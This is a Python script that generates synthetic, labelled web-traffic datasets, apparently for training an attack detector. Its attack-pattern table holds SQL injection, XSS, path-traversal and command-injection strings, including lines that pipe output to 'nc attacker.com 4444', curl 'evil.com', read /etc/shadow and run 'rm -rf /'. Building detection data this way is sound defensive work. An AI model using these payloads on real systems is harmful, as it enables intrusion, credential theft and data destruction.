import pandas as pd
import numpy as np
import random
from datetime import datetime, timedelta
import json
from pathlib import Path
from collections import defaultdict

np.random.seed(42)
random.seed(42)

class TrafficGenerator:
    def __init__(self):
        self.user_agents = {
            'browser': [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
                "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            ],
            'mobile': [
                "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
                "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
                "Mozilla/5.0 (iPad; CPU OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
            ],
            'bot': [
                "Googlebot/2.1 (+http://www.google.com/bot.html)",
                "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
                "Python-Requests/2.31.0",
                "curl/7.88.1",
                "Scrapy/2.11.0",
            ]
        }
        
        self.endpoints = {
            'public': [
                '/', '/home', '/about', '/contact', '/products', '/services',
                '/blog', '/faq', '/pricing', '/features', '/download'
            ],
            'api': [
                '/api/v1/users', '/api/v1/products', '/api/v1/orders',
                '/api/v1/auth/login', '/api/v1/auth/logout', '/api/v1/search',
                '/api/v1/analytics', '/api/v1/settings'
            ],
            'auth': [
                '/login', '/logout', '/register', '/forgot-password',
                '/reset-password', '/profile', '/account/settings'
            ],
            'admin': [
                '/admin', '/admin/dashboard', '/admin/users',
                '/admin/settings', '/admin/logs', '/admin/config'
            ]
        }
        
    def generate_session(self, session_id, start_time, is_attack=False):
        """Generate a user session with multiple requests"""
        requests = []
        current_time = start_time
        source_ip = f"192.168.{random.randint(1,255)}.{random.randint(1,255)}"
        
        # Normal session: 3-10 requests
        num_requests = random.randint(3, 10) if not is_attack else random.randint(1, 3)
        
        for i in range(num_requests):
            if is_attack:
                request = self.generate_attack_request(source_ip, current_time, session_id)
            else:
                request = self.generate_normal_request(source_ip, current_time, session_id, i)
            
            requests.append(request)
            current_time += timedelta(seconds=random.randint(1, 30))
        
        return requests
    
    def generate_normal_request(self, source_ip, timestamp, session_id, request_num):
        """Generate a normal HTTP request"""
        
        # Select endpoint type based on session flow
        if request_num == 0:
            endpoint = random.choice(self.endpoints['public'])
        elif request_num < 3:
            endpoint = random.choice(self.endpoints['public'] + self.endpoints['api'])
        else:
            if random.random() < 0.2:
                endpoint = random.choice(self.endpoints['auth'])
            else:
                endpoint = random.choice(self.endpoints['public'] + self.endpoints['api'])
        
        method = 'GET' if random.random() < 0.7 else random.choice(['POST', 'PUT', 'DELETE'])
        
        # Add query parameters sometimes
        if random.random() < 0.3 and method == 'GET':
            params = []
            for _ in range(random.randint(1, 3)):
                key = random.choice(['q', 'id', 'page', 'limit', 'filter', 'sort'])
                value = random.choice(['test', '123', 'asc', 'desc', 'product'])
                params.append(f"{key}={value}")
            endpoint += '?' + '&'.join(params)
        
        # Request rate calculation
        hour = timestamp.hour
        # Simulate daily patterns: higher traffic during business hours
        base_rate = 100
        if 9 <= hour <= 17:
            request_rate = base_rate * random.uniform(1.5, 2.5)
        elif 18 <= hour <= 22:
            request_rate = base_rate * random.uniform(1.0, 1.5)
        else:
            request_rate = base_rate * random.uniform(0.3, 0.8)
        
        return {
            'timestamp': timestamp.isoformat(),
            'source_ip': source_ip,
            'session_id': session_id,
            'method': method,
            'url': endpoint,
            'status_code': random.choices([200, 201, 204, 301, 302, 304, 404], 
                                         weights=[70, 10, 5, 5, 5, 3, 2])[0],
            'response_size': random.randint(500, 50000),
            'response_time': round(random.uniform(0.01, 0.5), 3),
            'user_agent': random.choice(self.user_agents['browser'] + self.user_agents['mobile']),
            'request_rate': round(request_rate, 2),
            'hour': hour,
            'day_of_week': timestamp.weekday(),
            'is_encrypted': 1 if random.random() < 0.8 else 0,  # 80% HTTPS
            'label': 'normal'
        }
    
    def generate_attack_request(self, source_ip, timestamp, session_id):
        """Generate malicious HTTP request"""
        
        attack_type = random.choice([
            'sql_injection', 'xss', 'path_traversal', 
            'command_injection', 'brute_force', 'api_abuse'
        ])
        
        attack_patterns = {
            'sql_injection': {
                'urls': [
                    "/login?username=admin' OR '1'='1",
                    "/search?q=' UNION SELECT * FROM users--",
                    "/product?id=1' AND 1=1--",
                    "/api/user?id=1 UNION SELECT password FROM admin",
                    "/search?q=1' ORDER BY 10--",
                ],
                'methods': ['GET', 'POST'],
                'user_agents': self.user_agents['bot']
            },
            'xss': {
                'urls': [
                    "/comment?text=<script>alert('XSS')</script>",
                    "/search?q=<img src=x onerror=alert(1)>",
                    "/profile?name=<svg onload=alert(document.cookie)>",
                    "/post?content=<iframe src=javascript:alert(1)>",
                ],
                'methods': ['GET', 'POST'],
                'user_agents': self.user_agents['browser']
            },
            'path_traversal': {
                'urls': [
                    "/download?file=../../etc/passwd",
                    "/view?path=../../../windows/system32/config/sam",
                    "/image?src=....//....//etc/shadow",
                    "/file?name=../../app/config/database.yml",
                ],
                'methods': ['GET'],
                'user_agents': self.user_agents['bot']
            },
            'command_injection': {
                'urls': [
                    "/ping?host=8.8.8.8; cat /etc/passwd",
                    "/system?cmd=ls -la | nc attacker.com 4444",
                    "/exec?command=whoami && curl evil.com",
                    "/run?script=test.sh; rm -rf /",
                ],
                'methods': ['GET', 'POST'],
                'user_agents': self.user_agents['bot']
            },
            'brute_force': {
                'urls': [
                    "/admin/login",
                    "/wp-admin",
                    "/administrator",
                    "/api/auth/login",
                ],
                'methods': ['POST'],
                'user_agents': self.user_agents['bot']
            },
            'api_abuse': {
                'urls': [
                    "/api/v1/users",
                    "/api/v1/products",
                    "/api/v1/data/export",
                    "/api/v1/admin/config",
                ],
                'methods': ['GET', 'POST', 'DELETE'],
                'user_agents': self.user_agents['bot']
            }
        }
        
        pattern = attack_patterns[attack_type]
        
        # Attacks typically have higher request rates (scanning/brute force)
        request_rate = random.uniform(50, 500)
        
        return {
            'timestamp': timestamp.isoformat(),
            'source_ip': source_ip,
            'session_id': session_id,
            'method': random.choice(pattern['methods']),
            'url': random.choice(pattern['urls']),
            'status_code': random.choices([400, 401, 403, 404, 500, 503],
                                         weights=[20, 15, 30, 20, 10, 5])[0],
            'response_size': random.randint(100, 5000),
            'response_time': round(random.uniform(0.05, 3.0), 3),
            'user_agent': random.choice(pattern['user_agents']),
            'request_rate': round(request_rate, 2),
            'hour': timestamp.hour,
            'day_of_week': timestamp.weekday(),
            'is_encrypted': 0,  # Attacks often use HTTP
            'attack_type': attack_type,
            'label': 'attack'
        }
    
    def generate_dataset(self, num_sessions=1000, attack_ratio=0.1):
        """Generate complete dataset with normal and attack traffic"""
        print(f"Generating {num_sessions} sessions with {attack_ratio*100}% attacks...")
        
        all_requests = []
        start_time = datetime.now() - timedelta(days=30)
        
        for session_id in range(num_sessions):
            # Randomly space out sessions over 30 days
            session_start = start_time + timedelta(
                seconds=random.randint(0, 30*24*3600)
            )
            
            is_attack = random.random() < attack_ratio
            
            requests = self.generate_session(
                f"session_{session_id}",
                session_start,
                is_attack
            )
            
            all_requests.extend(requests)
        
        df = pd.DataFrame(all_requests)
        
        # Sort by timestamp
        df['timestamp'] = pd.to_datetime(df['timestamp'])
        df = df.sort_values('timestamp').reset_index(drop=True)
        
        return df

def main():
    print("\n" + "="*70)
    print("Generating Comprehensive Synthetic Traffic Dataset")
    print("="*70 + "\n")
    
    generator = TrafficGenerator()
    
    # Generate different datasets for different purposes
    
    # 1. Training dataset (large, balanced)
    print("1. Generating training dataset...")
    train_df = generator.generate_dataset(num_sessions=2000, attack_ratio=0.15)
    train_path = Path("data/raw/synthetic_traffic_train.csv")
    train_df.to_csv(train_path, index=False)
    print(f"   Saved {len(train_df)} requests to {train_path}")
    
    # 2. Validation dataset
    print("\n2. Generating validation dataset...")
    val_df = generator.generate_dataset(num_sessions=500, attack_ratio=0.15)
    val_path = Path("data/raw/synthetic_traffic_val.csv")
    val_df.to_csv(val_path, index=False)
    print(f"   Saved {len(val_df)} requests to {val_path}")
    
    # 3. Test dataset with different attack ratio
    print("\n3. Generating test dataset...")
    test_df = generator.generate_dataset(num_sessions=500, attack_ratio=0.2)
    test_path = Path("data/raw/synthetic_traffic_test.csv")
    test_df.to_csv(test_path, index=False)
    print(f"   Saved {len(test_df)} requests to {test_path}")
    
    # Print statistics
    print("\n" + "="*70)
    print("Dataset Statistics")
    print("="*70)
    
    for name, df in [("Training", train_df), ("Validation", val_df), ("Test", test_df)]:
        print(f"\n{name} Dataset:")
        print(f"  Total requests: {len(df)}")
        print(f"  Normal: {len(df[df['label']=='normal'])} ({len(df[df['label']=='normal'])/len(df)*100:.1f}%)")
        print(f"  Attack: {len(df[df['label']=='attack'])} ({len(df[df['label']=='attack'])/len(df)*100:.1f}%)")
        
        if 'attack_type' in df.columns:
            print(f"\n  Attack types:")
            attack_counts = df[df['label']=='attack']['attack_type'].value_counts()
            for attack_type, count in attack_counts.items():
                print(f"    - {attack_type}: {count}")

if __name__ == "__main__":
    main()
